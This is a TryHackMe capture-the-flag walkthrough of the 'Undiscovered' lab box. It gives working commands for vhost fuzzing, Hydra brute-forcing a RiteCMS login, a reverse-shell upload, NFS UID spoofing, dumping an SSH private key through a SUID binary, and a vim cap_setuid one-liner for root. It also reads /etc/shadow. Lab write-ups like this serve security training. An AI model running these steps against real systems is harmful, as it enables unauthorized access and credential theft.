# TryHackMe — Undiscovered

> **Virtual Host Discovery | NFS UID Spoofing | RiteCMS Brute Force & File Upload RCE | SUID Arbitrary File Read | Linux Capabilities (vim) Privilege Escalation**

![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange)
![Focus](https://img.shields.io/badge/Focus-Privilege%20Escalation-blue?style=flat-square)
![Status](https://img.shields.io/badge/Status-Completed-success?style=flat-square)


> A multi-vhost box hiding a vulnerable CMS, a misconfigured NFS export, and two separate privilege escalation primitives layered on top of each other. Brute-forcing a CMS login leads to a file-upload shell; spoofing a local UID to ride an NFS export exposes a SUID binary with an arbitrary file-read bug; and a Linux capability on `vim` finishes the job.

---

## 🗺️ Attack Path Summary

```
Nmap scan (22, 80, 111, 2049)
        │
        ▼
undiscovered.thm hint page → ffuf vhost fuzzing → deliver.undiscovered.thm
        │
        ▼
RiteCMS 2.2.1 identified
        │
        ▼
Hydra brute-force → admin:liverpool
        │
        ▼
Admin File Manager → upload PHP reverse shell → www-data
        │
        ▼
/etc/exports → /home/william exported (rw, root_squash) to any host
        │
        ▼
/etc/passwd → william's UID is 3003
        │
        ▼
Create matching local UID 3003 → mount NFS share → read user.txt (FLAG)
        │
        ▼
Discover SUID/SGID "script" owned by leonard
        │
        ▼
./script /.ssh/id_rsa → arbitrary file read → dumps leonard's private key
        │
        ▼
ssh -i id_rsa leonard@target → foothold as leonard
        │
        ▼
linpeas.sh → vim.basic has cap_setuid+ep
        │
        ▼
vim.basic -c ':py3 os.setuid(0); os.execl(...)' → root shell
        │
        ▼
cat root.txt → FLAG
```

---

## 1. Reconnaissance — Nmap Scan

```bash
nmap -sV -sC 10.48.128.241
```

<img width="761" height="574" alt="1" src="https://github.com/user-attachments/assets/e7c3447e-0697-4ef0-a68d-b8b7739ac677" />

**Results:**

|   Port   | Service |                         Notes                          |
|----------|---------|--------------------------------------------------------|
|  22/tcp  |   ssh   |            OpenSSH 7.2p2 Ubuntu 4ubuntu2.10            |
|  80/tcp  |  http   | Apache 2.4.18 — redirects to `http://undiscovered.thm` |
| 111/tcp  | rpcbind |                          —                             |
| 2049/tcp |   nfs   |  NFS v2-4, with `nlockmgr` and `nfs_acl` also exposed  |

An exposed NFS service alongside a web app is an early hint that file-sharing misconfiguration will matter later.

### Checking NFS exports directly

```bash
showmount -e undiscovered.thm
```

<img width="343" height="64" alt="2" src="https://github.com/user-attachments/assets/111e6a8f-f875-4d60-9422-66ed9f88b779" />

`showmount` doesn't register cleanly here — the exports will need to be discovered a different way (later, by reading `/etc/exports` directly after gaining a shell).

---

## 2. Web Recon

```
http://undiscovered.thm
```

<img width="597" height="239" alt="3" src="https://github.com/user-attachments/assets/11dbae36-f150-437e-b90e-4e8f012046ab" />

```
Remember....
The path should be the darker one...
```

A cryptic nudge toward further enumeration rather than a direct clue.

### Virtual host discovery

```bash
ffuf -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://undiscovered.thm/ -H "Host: FUZZ.undiscovered.thm" -fw 18 -fl 69
```

<img width="1266" height="501" alt="4" src="https://github.com/user-attachments/assets/3c9a10e8-ee4f-4691-a72f-34a29cd35b2e" />

```
deliver    [Status: 200]
booking    [Status: 200]
```

### Adding the host

```
10.48.128.241   undiscovered.thm   deliver.undiscovered.thm
```

<img width="532" height="125" alt="5" src="https://github.com/user-attachments/assets/bcb90e6f-6ffe-435b-8722-e91991067d17" />

---

## 3. Finding RiteCMS

<img width="1074" height="473" alt="6" src="https://github.com/user-attachments/assets/76e4d164-b4c3-457f-9d0e-43de383f4425" />

```
Powered by RiteCMS Version:2.2.1
```

A fingerprinted CMS version to investigate for known vulnerabilities or weak credentials.

### The login page

```
http://deliver.undiscovered.thm/cms/index.php
```

<img width="788" height="349" alt="7" src="https://github.com/user-attachments/assets/d14c95cb-f239-48da-999f-257ea5bd7e9e" />

---

## 4. Brute-Forcing the Login

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt deliver.undiscovered.thm http-post-form "/cms/index.php:username=^USER^&userpw=^PASS^:User unknown or password wrong" -f
```

<img width="930" height="232" alt="8" src="https://github.com/user-attachments/assets/ab1a5ada-c9d6-4b65-84ff-b7b0449381f2" />

🔑 **Credentials found:** `admin : liverpool`

---

## 5. RCE via the File Manager

Logged into the RiteCMS admin panel, which includes a built-in **File Manager** supporting arbitrary file uploads.

<img width="653" height="626" alt="9-1" src="https://github.com/user-attachments/assets/51db5c8e-51e0-4cc0-90df-dd5006e2fcc0" />

<img width="526" height="253" alt="9-2" src="https://github.com/user-attachments/assets/68b125f6-7c4f-4802-88e8-ae6a0de05677" />

### Triggering the shell

Visiting the uploaded `rev.php`:

<img width="925" height="262" alt="9-3" src="https://github.com/user-attachments/assets/e855a820-9172-4ed7-9b3d-09b17bef293d" />

---

## 6. Discovering the NFS Misconfiguration

<img width="312" height="108" alt="10" src="https://github.com/user-attachments/assets/7bbd88c6-84f0-4e21-855f-1f3cf5102f69" />

```bash
cat /etc/exports
```

<img width="752" height="235" alt="11" src="https://github.com/user-attachments/assets/a38666bf-32be-45fa-ab7a-be39a2afe1e8" />

```
/home/william    *(rw,root_squash)
```

**Any host** can mount `/home/william` read-write. `root_squash` prevents a remote root user from acting as root on the share, but it does **not** protect against a regular user ID match.

### Finding the target UID

<img width="768" height="588" alt="12-1" src="https://github.com/user-attachments/assets/cd46a3f5-4018-4b68-b52f-788f2ab9c744" />

```
william:x:3003:3003:/home/william:/bin/bash
leonard:x:1002:1002:/home/leonard:/bin/bash
```

---

## 7. Exploiting the NFS Export via UID Spoofing

NFS (without Kerberos) trusts the client's claimed UID/GID. By creating a **local user with the same UID as `william`**, the attacking machine can mount the share and read/write as if it were that user.

```bash
sudo useradd -u 3003 william
```

<img width="330" height="52" alt="12-2" src="https://github.com/user-attachments/assets/4ae184b4-6928-4d2a-a145-342b885aeb30" />

```bash
mkdir /home/william
su william
id
```

<img width="473" height="132" alt="12-3" src="https://github.com/user-attachments/assets/0ab5598e-2775-460f-b79c-92dac9f9231e" />

### Mounting the share

<img width="571" height="172" alt="13" src="https://github.com/user-attachments/assets/af5da20d-2c9d-4a47-9ccf-ae163fd651da" />

```
admin.sh  script  user.txt
```

🚩 **Flag:** `THM{8d7b7299cccd1796a61915901d0e091c}`

---

## 8. Finding an Exploitable SUID Binary

Back on the `www-data` shell, directly accessing `/home/william` was initially blocked:

<img width="377" height="49" alt="14-1" src="https://github.com/user-attachments/assets/1c000e6d-deba-4396-9329-9a2705cdb577" />

Using the NFS mount (as the locally-created, UID-matching `william`), the directory's permissions were relaxed to make further inspection possible:

```bash
chmod 777 /home/william
ls -la
```

<img width="525" height="227" alt="14-2" src="https://github.com/user-attachments/assets/7ee3c219-b834-4d68-aaea-a5887728f8a9" />

Back on the target's own shell, the same file now resolves its true local ownership:

<img width="493" height="247" alt="14-3" src="https://github.com/user-attachments/assets/9abf7ceb-afea-4187-b91c-c563a7fb5026" />

`script` is **SUID+SGID**, owned by `leonard` — executing it runs with `leonard`'s privileges.

---

## 9. Abusing the SUID Binary — Arbitrary File Read

<img width="932" height="602" alt="15" src="https://github.com/user-attachments/assets/33bf24fa-bfa2-4a06-938c-9b94ca0781ad" />

Testing it with a file path argument:

```bash
./script /.ssh/id_rsa
```

The binary happily **prints the contents of `leonard`'s private SSH key** — an arbitrary file read vulnerability running with `leonard`'s effective privileges, visible in the same screenshot above (image 15).

---

## 10. SSH Access as `leonard`

Saved the dumped key locally and connected:

<img width="701" height="562" alt="16" src="https://github.com/user-attachments/assets/a8e0a71d-09dc-432b-b3bd-69e0974f9bab" />

```
uid=1002(leonard) gid=1002(leonard) groups=1002(leonard),3004(developer)
```

Foothold achieved as `leonard`.

---

## 11. Privilege Escalation Enumeration — LinPEAS

<img width="916" height="284" alt="17" src="https://github.com/user-attachments/assets/f612472c-66c8-4386-8344-0a93c6c6a312" />

### Finding a dangerous capability

<img width="581" height="171" alt="17-2" src="https://github.com/user-attachments/assets/70649635-551c-439c-b3bc-2aa457609c95" />

```
/usr/bin/vim.basic = cap_setuid+ep
```

`vim`'s Python integration can be abused directly with this capability present.

---

## 12. Escalating to Root via `vim.basic`

```bash
/usr/bin/vim.basic -c ':py3 import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'
```

<img width="941" height="48" alt="18-1" src="https://github.com/user-attachments/assets/cce32aa0-c8be-4ff4-a768-3f658424ac65" />

<img width="565" height="160" alt="18-2" src="https://github.com/user-attachments/assets/fca21e5d-9413-4819-b09b-1d93054c986e" />

```
uid=0(root) gid=1002(leonard) groups=1002(leonard),3004(developer)
```

Effective root achieved via the `cap_setuid` capability on `vim.basic`.

---

## 13. Capturing the Root Flag

```bash
cat root.txt
cat /etc/shadow
```

<img width="902" height="243" alt="18-3" src="https://github.com/user-attachments/assets/8827211e-770c-413e-9b42-26e7d5fad5b6" />

---

